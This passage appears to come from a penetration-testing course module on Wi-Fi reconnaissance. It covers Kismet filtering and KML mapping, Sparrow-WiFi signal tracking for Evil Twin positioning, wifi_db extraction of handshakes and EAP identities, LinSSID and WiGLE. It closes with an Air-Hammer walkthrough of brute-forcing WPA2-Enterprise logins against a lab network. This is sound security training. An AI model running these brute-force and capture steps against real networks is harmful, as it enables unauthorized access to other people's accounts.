By staying on one channel, we reduce interference from other access points and collect cleaner data related to our target. This can improve scan accuracy, especially in dense wireless environments. To further refine results, we can edit the `/etc/kismet/kismet_filter.conf` file.

### Filtering by Signal Strength

Kismet lets us ignore weak signals when calculating device location data. While all packets are still logged, this setting prevents low-signal packets from skewing geographic estimates.

```kismet_filter.conf
# Signal threshold filtering for locational information
# Kismet logs ALL packets with signal data, regardless of this option.
# With this threshold set, Kismet will not consider packets with signals weaker than this
# threshold for the running average location calculations.
#
# Signal is in dBm and applied to all packet types; packet types which do not report a 
# signal level will use all packets.
#
# A strong or weak signal may not indicate distance, enable this option with caution.
#
#device_location_signal_threshold_dbm=-65
```

Keep in mind that strong signal strength doesn’t always indicate close proximity. However, filtering out weaker signals can still improve focus when you're targeting nearby or relevant access points. 

### Filtering by MAC Address

Kismet also supports MAC address-based logging filters. You can include or exclude devices either by individual MACs or entire address ranges. This approach can reduce noise in your scan results, especially if several devices share similar BSSIDs or if you want to omit access points that fall outside your assessment scope.

```kismet_filter.conf
# Specific devices can be included or excluded from logging based on MAC
# address.  This will filter all devices of that MAC from the log; they
# will still be tracked, but will not be written to the log.
# kis_log_device_filter=phyname,macaddress,value
#
# MACs can be specified as single MACs or as masked MAC groups
#
# kis_log_device_filter=IEEE802.11,aa:bb:cc:dd:ee,pass
# kis_log_device_filter=IEEE802.11,11:22:33:00:00:00/FF:FF:FF:00:00:00,block
```

Lastly, the `/etc/kismet/kismet_80211.conf` file allows you to customize what fingerprinting information Kismet collects. By default, it extracts several key attributes that help identify and differentiate access points and client devices:

| **Fingerprinting Attribute** | **Description** |
|--------------|-----------------|
| `Supported Basic Rates` | Lists legacy 802.11 rates the device can use. Can suggest device age/type.  |
| `Extended Supported Rates` | Includes higher data rates beyond the basic set. Helps ID newer chipsets. |
| `Internetworking` | Advertises info for Hotspot 2.0 (Passpoint). Common on enterprise/public APs. |
| `Extended Capabilities` | Encodes support for 802.11n/ac/ax, HT/VHT/HE. Reveals client/AP capabilities. |
| `SSID` | The network name. Unique values or patterns may imply vendor or deployment.  |
| `Cipher` | Indicates encryption type in use (e.g., TKIP, CCMP) |
| `OWE Transitional Data`| Shows Opportunistic Wireless Encryption settings. Seen in WPA3 transitional. |


This list is not exhaustive, as more options can be found in the `kismet_80211.conf` file. These attributes can help us recognize device types, misconfigurations, or unique patterns in how networks behave.

In the next section, we'll take a look at how to use Kismet's captured data to plot wireless networks on a map using Google Earth. We'll also cover common pitfalls and practical tips for improving location accuracy during wireless reconnaissance.

---


# KismetDB Tools

Once a Kismet scan has been completed, whether on foot, in a vehicle, or from a fixed location, a unified `.kismet` log file will be saved in the working directory. 

```shell
ls /home/wifi/kismet/kismet-logs

Kismet-yyyymmdd-xx-xx-xx-1.kismet
```

This log file contains all of the data captured during the session, including information about nearby access points, clients, and packets. Using [KismetDB Tools](https://www.kismetwireless.net/docs/readme/kismetdb/), we can process the `.kismet` file and transform it into into structred, readable information. 

#### Installing KismetDB Tools

To install `kistmet-logtools`, we can use our package manager.

```shell
sudo apt-get install kismet-logtools
```

Alternatively, we can clone from the Github source.

```shell
git clone https://www.kismetwireless.net/git/python-kismet-db.git
```

Once installed, we'll have access to several utilities for extracting and converting Kismet log data.

---

## Viewing Session Statistics

To improve the accuracy of our scanning efforts, it makes sense to begin by reviewing the overall session statistics. The [kismetdb_statistics](https://www.kismetwireless.net/docs/readme/kismetdb/kismetdb_statistics/) tool shows how many devices were detected, how many data sources were active, and the total number of packets captured. Reviewing these statistics gives insight into how much noise was collected during longer scans, and whether adjustments to filters or scope are needed.

To generate a session summary with `kismetdb_statistics`, provide the `--in` flag followed by the name of the log file.

```shell
sudo kismetdb_statistics --in Kismet-yyyymmdd-xx-xx-xx-1.kismet

  KismetDB version: x
  Packets: 2689
  Non-packet data: 52
  Devices: 562
  Devices seen between: xxxx-xx-xx xx:xx:xx (xxxxxxxxxx) to xxxx-xx-xx xx:xx:xx (xxxxxxxxxx)
  2 datasources
    xxx-xxxx    rtxxxx-x         
      Hardware: RTLxxxxx OEM
      Packets: xxxx
<SNIP>
```

In this example, `562` devices were detected, which is far more than we would want to visualize or investigate manually. As such, we may want to consider going back and redefining our filters to collect more pertinent information.

### Converting to JSON

Once a Kismet scan has been completed, we may want to extract more focused information from the captured dataset. A good starting point is converting the `.kismet` log file into JSON format. This makes it much easier to analyze individual attributes like MAC addresses, SSIDs, encryption types, and channels.

To convert the log file to JSON, use [kismetdb_dump_devices](https://www.kismetwireless.net/docs/readme/kismetdb/kismetdb_device_json/).

```shell
sudo kismetdb_dump_devices --ekjson --in Kismet-yyyymmdd-xx-xx-xx-1.kismet --out alldevices.json
```

If we are only interested in the list of collected BSSIDs, we can use the `jq` command-line tool.

```shell
sudo apt install jq
jq -r '.kismet_device_base_macaddr // empty' alldevices.json

14:AB:3C:D1:92:7E
58:EF:68:4A:0C:23
9C:5D:12:AE:88:31
02:1A:4B:7F:90:56
B4:2E:99:00:33:AA
C8:3D:76:58:1B:2D
FA:91:34:CD:45:66
60:29:D2:7B:9E:F1
7A:11:FF:22:44:88
AE:04:B3:6D:77:99
<SNIP>
```

While this gives us a flat list of MAC addresses, it lacks the broader context we need for refining filters or prioritizing targets. Fortunately, Kismet stores a rich set of metadata for each device, which we can extract for a deeper understanding.

Below are some of the fields we might want to examine.

| **Field** | **Description** |
|------------------|-----------------|
| `kismet_device_base_macaddr` | The MAC address of each access point or client captured during the scan. |
| `kismet_device_base_channel` | The Wi-Fi channel the device was observed operating on. |
| `kismet_device_base_commonname` | Usually the ESSID of an access point, or the device name of a client. |
| `kismet_device_base_crypt` | The encryption type in use, such as WPA2, WPA3, or Open. |

We can combine these into a single command to generate a summary that includes BSSID, channel, SSID, and encryption type.

```shell
jq -r '{mac: .kismet_device_base_macaddr, channel: .kismet_device_base_channel, ssid: .kismet_device_base_commonname, encryption: .kismet_device_base_crypt} | @json' alldevices.json

{"mac":"14:AB:3C:D1:92:7E","channel":"1","ssid":"CoffeeNet","encryption":""}
{"mac":"58:EF:68:4A:0C:23","channel":"10","ssid":"Workgroup-WiFi","encryption":""}
{"mac":"9C:5D:12:AE:88:31","channel":"1","ssid":"NetZone-1","encryption":"WPA3-SAE"}
{"mac":"02:1A:4B:7F:90:56","channel":"1","ssid":"NetZone-2","encryption":"WPA2-CCMP"}
{"mac":"B4:2E:99:00:33:AA","channel":"1","ssid":"PrinterNet","encryption":""}
{"mac":"C8:3D:76:58:1B:2D","channel":"10","ssid":"SmartCamAP","encryption":""}
{"mac":"FA:91:34:CD:45:66","channel":"10","ssid":"SecurityWiFi","encryption":""}
{"mac":"60:29:D2:7B:9E:F1","channel":"10","ssid":"IoT-Network","encryption":""}
{"mac":"7A:11:FF:22:44:88","channel":"1","ssid":"Guest_WiFi","encryption":"WPA2-PSK"}
<SNIP>
```

This kind of output gives us a clearer picture of which devices were active during our session and what kind of security they presented. From here, we can decide which MAC ranges to allow or block in future scans.

### Converting to Google Earth Format

If GPS data was collected during the scan, we can take our `.kismet` file and convert it into [KML](https://developers.google.com/kml/documentation/kml_tut) format. This allows us to plot wireless devices on a map in Google Earth. The converted file retains information such as SSID, encryption type, channel, and GPS coordinates.

A simplified portion of a converted `KML` file might look like this:

```KML
<?xml version="1.0" encoding="UTF-8"?>
<kml xmlns="http://www.opengis.net/kml/2.2" xmlns:gx="http://www.google.com/kml/ext/2.2">
<Document id="1">
<Style id="btle"><LabelStyle><color>#ffFF0000</color></LabelStyle><IconStyle><color>#ffFF0000</color></IconStyle></Style>
<Style id="zigbee"><LabelStyle><color>#ff0000FF</color></LabelStyle><IconStyle><color>#ff0000FF</color></IconStyle></Style>
<name>Kismet</name>
<Placemark id="0"><name>HTB-Wireless</name><description>Name:HTB-Wireless
IEEE802.11
Channel:11
Crypt:WPA2-CCMP</description><Point id="0"><coordinates>-135,80,5000.0000000000</coordinates></Point></Placemark>
<Placemark id="15"><name>HTB-Guest</name><description>Name:HTB-Guest
IEEE802.11
Channel:11
Crypt:Open</description><Point id="15"><coordinates>-115,80,5000.0000000000</coordinates></Point></Placemark>
<snip>
</kml>
```

To generate this file from our Kismet session, we will use `kismetdb_to_kml`.

```shell
sudo kismetdb_to_kml --in Kismet-yyyymmdd-xx-xx-xx-1.kismet --out geo.kml
```

Once the `.kml` file is created, it can be opened directly in [Google Earth](https://www.google.com/url?sa=t&source=web&rct=j&opi=89978449&url=https://earth.google.com/web&ved=2ahUKEwismq3l5dyQAxXf5skDHSMrH-oQFnoECAwQAQ&usg=AOvVaw25Rnm1mi6dA9iXjdZ7BBgZ_).

![Google Earth view of the Arctic Ocean with labeled points: HTB-Lobby-Guest, HTB-Admin, HTB-Wireless, HTB-Internal, and a popup for HTB-Guest showing network details.](images/module-298-010.png)

Each marker represents a device discovered during the scan. Clicking on a marker reveals details such as the SSID, channel, and encryption type. This gives us a convenient way to correlate access points with physical locations, based on signal capture and GPS coordinates.

### Troubleshooting Common Location Issues

While Kismet does a solid job of estimating device locations, the accuracy of the output can vary depending on how the scan was conducted. Here are some common challenges and how to address them.

| **Problem** | **Suggestion** |
|-------------|----------------|
| `Devices appear in the wrong location` | Try scanning more slowly, or revisit the area to increase the number of samples captured. Greater sample density improves accuracy. |
| `The map contains too many unrelated devices` | Refine your filters in the **kismet.conf** or **kismet_filter.conf** file to exclude out-of-scope MAC addresses or weak signals. You can also manually hide devices within Google Earth. |

If your results are noisy or inconsistent, it may be worth re-running your scan with updated filters and settings. Repeating the scan under better conditions and regenerating the KML output will usually lead to a cleaner, more accurate map. For more precise location data, you might consider incorporating signal strength analysis into your workflow. Tools that provide real-time visualization of RSSI data can help pinpoint where each signal was strongest. We will explore one such tool in the next section: `Sparrow Wifi`.

## Final Notes

Kismet allows us to move beyond raw packet capture and into structured analysis and visualization. Ultimately, reconnaissance comes down to clarity and environmental awareness. As we continue, we will look at additional tools to help us further refine our recon.

---


# Sparrow-Wifi

---

When discussing wireless reconaissance, we would be remiss not to cover [Sparrow-wifi](https://github.com/ghostop14/sparrow-wifi), the self-described `spectral awareness` tool. Among its features, we will focus primarily on is its ability to locate access points through signal telemetry and optional GPS integration.

#### Installation

Typically, the easiest way to install Sparrow-wifi is through the `apt` package manager.

```shell
sudo apt-get install sparrow-wifi
```

Alternatively, we can clone the tool from its GitHub repository.

```shell
git clone https://github.com/ghostop14/sparrow-wifi.git
```

Before launch, be sure to install the required Python dependencies.

```shell
pip3 install gps3 python-dateutil requests pyqt5 pyqtchart numpy matplotlib
```

---

## Launching Sparrow-Wifi for the First Time

Once dependencies are installed, we can launch Sparrow via the `sparrow-wifi.py` script.

```shell
sudo -E python3 sparrow-wifi.py
```

This opens the main dashboard. Here, you can select your scan mode (Normal or Hunt), choose your wireless interface, and access other settings that populate as the scan progresses.

![Sparrow-WiFi Analyzer interface with empty Wi-Fi network table and blank 2.4 GHz and 5 GHz signal strength graphs.](/content/modules/194/Sparrow-wifi/Screenshot1/nonono.txt)

If your wireless card supports only 2.4 GHz, only 2.4 GHz networks will appear. However, dual-band cards will reveal 5 GHz networks as well.

![Sparrow-WiFi Analyzer showing detected Wi-Fi networks with details like SSID, vendor, channel, signal strength, and a graph of 2.4 GHz signals; no 5 GHz networks detected.](/content/modules/194/Sparrow-wifi/Screenshot2/nonono.txt)

Alternatively, if our card is capable of 5G, we would also see the networks here:

![Sparrow-WiFi Analyzer showing detected Wi-Fi networks with details like SSID, vendor, channel, and signal strength, plus signal graphs for both 2.4 GHz and 5 GHz bands.](/content/modules/194/Sparrow-wifi/Screenshot3/nonono.txt)

Sparrow captures a variety of data, including SSID, encryption type, MAC address, and operating channel. Incidentally, this type of visibility can help us spot overlapping networks, or recognize when channel-switching occurs.

---

## Signal Strength Tracking and Access Point Discovery

Sparrow-WiFi supports signal telemetry, which we can use to monitor the signal strength of an access point over time. When combined with GPS data, we may be able to estimate the physical location of the device we are tracking.

To begin collecting telemetry data, we can right-click on a network from the list and start signal tracking.

![Network Telemetry for HTB-Wireless-5g showing a steady signal at -36 dBm, a radar-style tracker, and a table of detected entries with matching signal strength and GPS coordinates.](/content/modules/194/Sparrow-wifi/Screenshot4/nonono.txt)

If we're general area of the target access point, we can simply walk toward it while the telemetry is running. As signal strength increases, we can infer that we are moving in the correct direction. This technique is relevant for any proximity-based attack (i.e., an Evil Twin attack), where we aim to outcompete the legitimate AP's signal strength to attract client devices.

![Diagram showing Victim PC connecting to Evil-Twin access point, which then connects to Legitimate AP.](images/module-298-012.png)

We can also use Sparrow to generate a visual heatmap based on recorded signal strength. We can do this by selecting `Create Access Point Map` under the `GEO` tab.

![Map Settings window with options for map type, coordinate set, output file path, map title, and OK or Cancel buttons.](/content/modules/194/Sparrow-wifi/Screenshot5/nonono.txt)

It's important to note that these maps rely on an older version of the `OpenLayers` JavaScript library. Since the original CDNs are no longer functional, we will need to download [Release v6.12.0](https://github.com/openlayers/openlayers/releases/tag/v6.12.0) and host both `ol.js` and `ol.css` locally for the maps to render properly.

---

## Identifying Network Groupings

In some cases, multiple access points may appear clustered closely together on the map. If they share similar coordinates, it's possible that they belong to the same physical deployment. For example, an organization may segment its wireless infrastructure into different SSIDs, such as:
- `Administrative traffic`  
- `Employee access`  
- `Guest usage`  
- `Printer or IoT devices`

This type of segmentation is commonly used to isolate business functions across separate wireless networks. We also might observe [backhaul](https://kb.netgear.com/000064886/What-is-backhaul) links or [mesh](https://kb.netgear.com/000064871/Whats-a-mesh-WiFi-system) nodes, which use separate interfaces for internal communication. Recognizing these configurations can help us understand how the network is distributed and how different components interact.

---


# Wifi_db

---

[Wifi_db](https://github.com/r4ulcl/wifi_db) is a post-capture analysis tool that converts wireless scan data (like `.cap` and `.csv` files) from Airodump-ng into a structured SQLite database. It then extracts meaningful artifacts such as captured handshakes (for use with hashcat), client probe requests, WPS data, and EAP identities. 

To launch the tool, we can execute `wifi_db.py` from the command line. The help menu, shown below, gives us an overview of its usage.

```shell
python3 wifi_db.py -h

usage: wifi_db.py [-h] [-v] [--debug] [-o] [-t LAT] [-n LON] [--source [{aircrack-ng,kismet,wigle}]] [-d DATABASE] capture [capture ...]

positional arguments:
  capture               capture folder or file with extensions .csv, .kismet.csv, .kismet.netxml, or .log.csv. If no extension is provided, all types will
                        be added. This option supports the use of wildcards (*) to select multiple files or folders.

options:
  -h, --help            show this help message and exit
  -v, --verbose         increase output verbosity
  --debug               increase output verbosity to debug
  -o, --obfuscated      Obfuscate MAC and BSSID with AA:BB:CC:XX:XX:XX-defghi (WARNING: replace all database)
  -t LAT, --lat LAT     insert a fake lat in the new elements
  -n LON, --lon LON     insert a fake lon in the new elements
  --source [{aircrack-ng,kismet,wigle}]
                        source from capture data (default: aircrack-ng)
  -d DATABASE, --database DATABASE
                        output database, if exist append to the given database (default name: db.SQLITE)
```

---

## Converting Capture Files

Before launching Wifi_db, we need to switch our adapter to monitor mode.

```shell
sudo airmon-ng start wlan0

Found 4 processes that could cause trouble.
Kill them using 'airmon-ng check kill' before putting
the card in monitor mode, they will interfere by changing channels
and sometimes putting the interface back in managed mode

    PID Name
    187 avahi-daemon
    205 wpa_supplicant
    211 avahi-daemon
    220 NetworkManager

PHY	Interface	Driver		Chipset

phy1	wlan0		mac80211_hwsim	HTB Chipset of 802.11 radio(s) for mac80211
		(mac80211 monitor mode vif enabled for [phy1]wlan0 on [phy1]wlan0mon)
		(mac80211 station mode vif disabled for [phy1]wlan0)
phy2	wlan1		mac80211_hwsim	HTB Chipset of 802.11 radio(s) for mac80211

```

Once we've enabled monitor mode, the next step is to gather wireless traffic using a capture tool like `airodump-ng`. And just so things don't get too cluttered, we'll create a new folder and save our scan results to it.

```shell
sudo mkdir scan-folder
sudo airodump-ng wlan0mon -w scan-folder/scan --manufacturer --wps --gpsd

11:09:24  Created capture file "scan-folder/scan-01.cap".

 CH  7 ][ GPS  *** No Fix! ***              ][ Elapsed: 31 mins ][ 2025-09-18 11:41 

 BSSID              PWR  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH WPS    ESSI              MANUFACTURER

 52:CD:8C:79:AD:14  -28     1337        0    0   1   54   WPA  TKIP   MGT         HackTheBox-Corp   Unknown                
 9C:9A:03:39:BD:7B  -28     1337       33    0   1   54   WPA3 CCMP   SAE         HackTheBox-Secure Unknown                


 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

 (not associated)   52:CD:8C:79:AD:87  -29    0 - 1      0      356                                                         
 9C:9A:03:39:BD:7B  02:00:00:00:02:00  -29    0 -18     20      132         HackTheBox-Secure
```

Airodump will generate multiple files (e.g., `scan-01.cap`, `scan-01.csv`) containing packet captures, metadata, and additional info such as vendor details, WPS status, and GPS coordinates (if enabled).

```shell
ls scan-folder/

scan-01.cap  scan-01.csv  scan-01.gps  scan-01.kismet.csv  scan-01.kismet.netxml  scan-01.log.csv
```

Next, we feed the captured files into `wifi_db.py`, which parses the raw data and stores it in an [SQLite](https://sqlite.org/about.html) database.

```shell
sudo python3 wifi_db.py scan-folder/scan-01

           _   __  _             _  _
__      __(_) / _|(_)         __| || |__
\ \ /\ / /| || |_ | |        / _` || '_ \
 \ V  V / | ||  _|| |       | (_| || |_) |
  \_/\_/  |_||_|  |_| _____  \__,_||_.__/
                     |_____|
                               by r4ulcl

/usr/bin/hcxpcapngtool
/usr/bin/tshark
['scan-folder/scan-01']
Download and load vendors
/tmp/tmpvlqxkuas
Parsing file: scan-folder/scan-01
Not format found!
Parsing file: scan-folder/scan-01.kismet.netxml
.kismet.netxml OK, errors 0
Parsing file: scan-folder/scan-01.kismet.csv
.kismet.csv OK, errors 0
Parsing file: scan-folder/scan-01.csv
.csv OK, errors 0
Parsing file: scan-folder/scan-01.log.csv
.log.csv done, errors 0
Parsing file: scan-folder/scan-01.cap
.cap Handshake done, errors 0
.cap WPS done, errors 0
.cap Identity done, errors 0
.cap MFP done, errors 0
CLEARED WHITELIST MACS

The output database is in the file: db.SQLITE
Use 'sqlitebrowser db.SQLITE' or other SQLITE program to view the data
```

Note that in the command above, we chose to process only the `scan-01` capture. Interestingly, wifi_db allows us to process not just individual captures, but entire directories as well.

In the command below, we are processing the contents of the `scan-folder` directory in its entirety while specifying a custom database name. 

```shell
sudo python3 wifi_db.py -d database.sqlite scan-folder

           _   __  _             _  _
__      __(_) / _|(_)         __| || |__
\ \ /\ / /| || |_ | |        / _` || '_ \
 \ V  V / | ||  _|| |       | (_| || |_) |
  \_/\_/  |_||_|  |_| _____  \__,_||_.__/
                     |_____|
                               by r4ulcl

You are using the latest version (1.5).

/usr/bin/hcxpcapngtool
/usr/bin/tshark
['scan-folder']
Download and load vendors
File was download within the last 2 hours - SKIP
Parsing folder: scan-folder
['scan-01.log.csv', 'scan-01.kismet.netxml', 'scan-01.kismet.csv', 'scan-01.csv', 'scan-01.cap']
File: 1 of 5

/home/wifi/Desktop/wifi_db/scan-folder/scan-01.log.csv
.log.csv done, errors 0
File: 2 of 5

/home/wifi/Desktop/wifi_db/scan-folder/scan-01.kismet.netxml
.kismet.netxml OK, errors 0
File: 3 of 5

/home/wifi/Desktop/wifi_db/scan-folder/scan-01.kismet.csv
.kismet.csv OK, errors 0
File: 4 of 5

/home/wifi/Desktop/wifi_db/scan-folder/scan-01.csv
.csv OK, errors 0
File: 5 of 5

/home/wifi/Desktop/wifi_db/scan-folder/scan-01.cap
.cap Handshake done, errors 0
.cap WPS done, errors 0
.cap Identity done, errors 0
.cap MFP done, errors 0
CLEARED WHITELIST MACS

The output database is in the file: database.sqlite
Use 'sqlitebrowser database.sqlite' or other SQLITE program to view the data
```

As we can see, the contents of the directory as a whole are processed (in this case it's our `scan-01` capture) and the data is saved to our uniquely named `database.sqlite`. Wildcards are supported as well (e.g., `captures/*`), offering us a simple way to process large sets of files in one step.

Once the parsing is complete, you can open the generated database with a tool such as [DB Browser for SQLite](https://sqlitebrowser.org/). 

```shell
sudo -E sqlitebrowser database.sqlite
```

On launch, you'll be met with the view from the `Database Structure` tab.

![DB Browser for SQLite showing database structure with tables like AP, Client, Connected, and schema details, plus cell editing options on the right.](images/module-298-021.png)

The tab to the right takes us to the `Browse Data` section. Here, we can see the list of our AP (in the tabel `AP`) along with SSID,ESSID, encryption type and other details.

![DB Browser for SQLite showing AP table with three Wi-Fi networks: HackTheBox-Secure, HackMe, and HackTheBox-Corp, including BSSID, channel, frequency, and encryption details.](images/module-298-020.png)

You can also change tables by using the drop-down. For example, the `ConnectedAP` table lists which access point has client connections.

![DB Browser for SQLite showing ConnectedAP table with one entry: BSSID 9C:9A:03:39:BD:7B, SSID HackTheBox-Secure, MAC 02:00:00:00:02:00, manufacturer unknown.](images/module-298-019.png)

Or, we could check the `Client` table to see the number of clients.

![DB Browser for SQLite showing Client table with two devices, their MAC addresses, unknown manufacturer, packet counts, device type "Misc," and first seen timestamps.](images/module-298-018.png)

Some of the other tables available include:

- `Handshake` - captured WPA/WPA2 handshakes for offline cracking (e.g., with hashcat).
- `Connected` - relationships between clients and access points.
- `Probe` - SSID probe requests sent by clients.
- `Identity` - enterprise authentication identities captured from EAP exchanges.
- `WPS` - information about WPS-enabled devices.
- `SeenAP / SeenClient` - timestamps and optional GPS coordinates for detected APs and clients.

Last but not least, the `Execute SQL` tab on the far right allows for custom SQL queries. This can be a game changer when sifting through large amounts of capture data.

![DB Browser for SQLite showing a "select * from AP;" query with results: three rows of Wi-Fi AP data including encryption, packets, coordinates, and first seen timestamp.](images/module-298-017.png)

---

## Moving On

By allowing us to interact with Wi-Fi data through a SQL-backed interface, `Wifi_db` fills an important niche. When dealing with large datasets (whether during analysis or presentation), this simple yet practical tool excels at making the information accessible and manageable.


<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><strong>Exercise:</strong> Additional capture data is given under <code>/opt/HTBCapture</code> for the lab exercise. Use that to answer the questions given below.</p>
    </div>
</div>

---


# LinSSID

---

`LinSSID` is a graphical Wi-Fi scanning tool for Linux that displays nearby wireless networks along with details such as SSID, BSSID, channel, signal strength, and encryption type. It serves as a Linux counterpart to tools like [inSSIDer](https://www.metageek.com/inssider/) on Windows, and operates by leveraging standard wireless utilities like `iwlist` and `iw`. The interface is built using [Qt](https://en.wikipedia.org/wiki/Qt_(software)) and presents scan results in both tabular and graphical formats. For this section, we will showcase [linSSID-ex](https://github.com/chunmeng/linssid-ex), an open-source version with extended functionality.

---

## Scanning With LinSSID

We begin by opening the Applications Menu, navigating to the Internet section, and selecting LinSSID.

![Desktop with Applications menu open, highlighting Internet submenu with Google Chrome, LinSSID, and Wireshark.](images/module-298-026.png)

Upon launch, we'll be prompted to authenticate.

![Authentication prompt for LinSSID asking the wifi user for a password, with Cancel and Authenticate buttons.](images/module-298-025.png)

Next, we select our wireless interface using the drop down menu, then click the `▶` button to begin surveying nearby networks.

![LinSSID interface paused with no Wi-Fi networks listed and an empty signal strength graph.](images/module-298-024.png)

After a short scan, LinSSID populates the main table with information about nearby access points. Below the table, three graphs appear: `2.4 GHz Channel`, `5 GHz Channel`, and `Time Graph`.

![LinSSID shows four Wi-Fi networks with details like SSID, MAC, channel, signal strength, and a graph of their 2.4 GHz signal levels.](images/module-298-023.png)

The Time Graph displays how signal strength changes over time for each detected access point.
- `X-axis`: Time, either in seconds or scan iterations  
- `Y-axis`: Signal strength in dBm  
- `Each colored line`: Represents one access point (identified by SSID or MAC) 
- `Flat line near -30 dBm`: Indicates a strong and stable signal  
- `Bouncing or dropping line`: Suggests interference, movement, or weak connectivity 

Whereas the Channels tabs show access point distribution across wireless channels.
- `X-axis`: Channel number (1–14 for 2.4 GHz, higher numbers like 36 or 44 for 5 GHz)  
- `Y-axis`:* Signal strength in dBm  
- `Each curve`: Represents an access point  
- `Height of the curve`: Reflects signal strength  
- `Width of the curve`: Indicates channel width (broader curves = wider bandwidth)  
- `Overlapping curves`: Suggests potential interferance or channel congestion  

---

## Editing Views

From the View tab, we can choose which details are presented on the main table, with each entry resulting in a column being added or removed.

![LinSSID with View menu open, showing column options, and a table of Wi-Fi networks with signal graph below.](images/module-298-022.png)

Although GUI-based tools are less common on Linux, LinSSID provides a straightforward way to conduct initial wireless reconnaissance and clearly display signal strength, channel usage, and access point details.

---


# Exploring WiGLE

---

[Wireless Geographic Logging Engine (WiGLE)](https://wigle.net) is an Open Source Intelligence (OSINT) platform designed to raise awareness about the visibility of wireless infrastructure. It aggregates crowd-sourced data on Wi-Fi access points and cell towers from around the world. Users contribute by uploading details such as SSID, MAC address, and GPS coordinates, which are then displayed on an interactive map. Each discovered network appears as a marker, allowing others to explore the global distribution of wireless and cellular signals.

![Wigle.net dashboard with Wi-Fi statistics, forum updates, account not verified alert, and a color-coded map showing Wi-Fi network density in a city grid.](images/module-298-031.png)

---

## WiGLE Registration

In order to use WiGLE, we first we need to [register](https://wigle.net/login) an account. Once complete, click on `View` → `Basic Search`.

![Wigle.net menu with "View" dropdown open, showing Basic Search, Advanced Search, and Map options. Wi-Fi statistics are visible below.](images/module-298-030.png)

Next, we will be presented with the "search for networks" screen. Underneath, we see the following options.

| **Option** | **Description** |
| --------------|-------------------|
| `WiFi` | Search Wi-Fi networks by location, SSID, or BSSID/MAC. Useful for mapping access points, locating open networks, and tracking hotspot availability. |
| `Cell` | Search cellular base stations using coordinates and cell metadata (cell IDs, network identifiers). Commonly used for tower mapping and coverage analysis. |
| `BT`   | Search Bluetooth (including BLE) devices by MAC ID, name, and uploaded location data. Useful for mapping beacons and other Bluetooth devices.  |

![WiFi network search form with fields for latitude, longitude, last updated, BSSID/MAC, SSID, and filters for free, commercial, or first-seen networks.](images/module-298-029.png)


## WiGLE Search

Now, let's say we want to look for an access point named `my wifi`. We could simply type "my wifi" into the `SSID/Network Name` input field and click `Query`. Once we submit the search, it will query the WiGLE database and show us the result.

![WiFi network search form with filters on the left and a list of matching WiFi networks with details like SSID, BSSID, channel, and dates on the right.](images/module-298-028.png)

Here, we see results for WEP and various types of WPA. The UI uses colored markers and icons to represent security states other attributes.

1. The `Red` output represents `WEP`
2. The `Yellow` output represents `WPA`
3. The `Green` output represents `WPA2/WPA3`

We can consult the map legend or hover over markers to see exact meanings for each color and icon.

Additionally, we can select an SSID from the results list to locate its position on the map. The map supports multiple view styles (e.g., satellite, street map) which we can toggle to get different geographic context.

![WiFi network search results for San Francisco, showing a list of networks on the left and a map with their locations on the right.](images/module-298-027.png)

---


# Air-Hammer

---

Bruteforcing refers to the process of systematically guessing credentials until a valid combination is found. Unlike offline password cracking, which targets captured handshake data or hash dumps, bruteforcing interacts with the live authentication service in real time. This requires a working connection and introduces additional considerations, such as rate limiting and account lockouts.

Given these constraints, choosing the right tool for the job is paramount. The first tool we will look at for live credential testing is [Air-Hammer](https://github.com/Wh1t3Rh1n0/air-hammer), a specialized utility for attacking WPA2-Enterprise networks. To understand its purpose, it helps to briefly compare WPA2-Enterprise with WPA2-PSK.

WPA2-PSK relies on a single shared password used by all clients. This approach is simple to deploy but introduces risk at scale, since anyone who learns the passphrase can gain access, and the key itself can be guessed or cracked offline using a captured handshake. WPA2-Enterprise, on the other hand, is built on [802.1X/EAP](https://www.intel.com/content/www/us/en/support/articles/000006999/wireless/legacy-intel-wireless-products.html#primary-content) and relies on a [RADIUS](https://www.rfc-editor.org/rfc/rfc7593.html#section-2.1.1) server to authenticate clients individually using usernames and passwords or client-side certificates. Common EAP types include `EAP-TLS`, `PEAP`, and `EAP-MSCHAPv2`.

This difference changes the nature of testing. Instead of capturing a handshake and cracking it offline, we now test live authentication attempts against the RADIUS backend. Air-Hammer allows us to do exactly that. We provide it with a target wireless interface, the SSID of the Enterprise network, and a list of credentials to test. This may be a static username with a password wordlist, or a full list of username-password pairs. Air-Hammer also supports rate limiting and pause intervals, both of which are important to avoid triggering lockout policies or raising suspicion on the network.


```shell
python2 air-hammer.py --help

usage: air-hammer.py -i interface -e SSID -u USERFILE [-P PASSWORD]
                     [-p PASSFILE] [-s line] [-w OUTFILE] [-1] [-t seconds]

Perform an online, horizontal dictionary attack against a WPA Enterprise
network.

optional arguments:
  -i interface  Wireless interface (default: None)
  -e SSID       SSID of the target network (default: None)
  -u USERFILE   Username wordlist (default: None)
  -P PASSWORD   Password to try on each username (default: None)
  -p PASSFILE   List of passwords to try for each username (default: None)
  -s line       Optional start line to resume attack. May not be used with a
                password list. (default: 0)
  -w OUTFILE    Save valid credentials to a CSV file (default: None)
  -1            Stop after the first set of valid credentials are found
                (default: False)
  -t seconds    Seconds to sleep between each connection attempt (default:
                0.5)
```

---


## Bruteforcing a Single Username

One common testing scenario involves a known or suspected valid username. In this example, we assume that the user `jarednexgent` is a legitimate account on the `HTB-Corp` WPA Enterprise network. This information may have been discovered in a captured EAP handshake or gathered through other forms of reconnaissance.

With the username saved, we proceed by running `air-hammer.py` to begin the online authentication attempts.


```shell
echo "jarednexgent" > user.txt
python2 air-hammer.py -i wlan1 -e HTB-Corp -p /opt/rockyou.txt -u user.txt

[0]  Trying jarednexgent:123456...
[0]  Trying jarednexgent:12345...
[0]  Trying jarednexgent:123456789...
[0]  Trying jarednexgent:password...
[0]  Trying jarednexgent:iloveyou...
[0]  Trying jarednexgent:princess...
[0]  Trying jarednexgent:1234567...
[0]  Trying jarednexgent:rockyou...
[0]  Trying jarednexgent:12345678...
[0]  Trying jarednexgent:abc123...
[0]  Trying jarednexgent:nicole...
[0]  Trying jarednexgent:daniel...
[0]  Trying jarednexgent:babygirl...
[0]  Trying jarednexgent:basketball...
[0]  Trying jarednexgent:pretty...
[0]  Trying jarednexgent:loveyou...
[0]  Trying jarednexgent:amanda...
[0]  Trying jarednexgent:hannah...
[0]  Trying jarednexgent:superman...
[!] VALID CREDENTIALS: jarednexgent:superman
```

Once valid credentials are found, they are printed to the screen. 

---

## Password Spraying

